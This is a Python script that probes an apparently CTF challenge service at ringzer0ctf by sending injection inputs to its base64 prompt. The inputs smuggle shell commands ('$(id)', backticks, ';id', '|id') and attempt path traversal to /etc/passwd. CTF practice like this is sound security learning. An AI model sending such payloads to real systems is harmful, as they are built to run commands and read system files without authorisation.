#!/usr/bin/env python3
import socket

HOST = "challenges.ringzer0ctf.com"
PORT = 10232


def once(line):
    with socket.create_connection((HOST, PORT), timeout=8) as sock:
        sock.settimeout(5)
        data = b""
        while b"Please enter your base 64 string:" not in data:
            data += sock.recv(4096)
        sock.sendall(line + b"\n")
        sock.settimeout(2)
        out = b""
        while True:
            try:
                chunk = sock.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            out += chunk
        return out


def main():
    probes = [
        b"$(printf SGVsbG8=)",
        b"`printf SGVsbG8=`",
        b"SGVsbG8=;id",
        b"SGVsbG8=$(id)",
        b"SGVsbG8=`id`",
        b"SGVsbG8=|id",
        b"SGVsbG8=/../../../../etc/passwd",
    ]
    for p in probes:
        out = once(p)
        printable = out.replace(b"\n", b"\\n")
        print(f"probe={p!r} out={printable!r}")


if __name__ == "__main__":
    main()
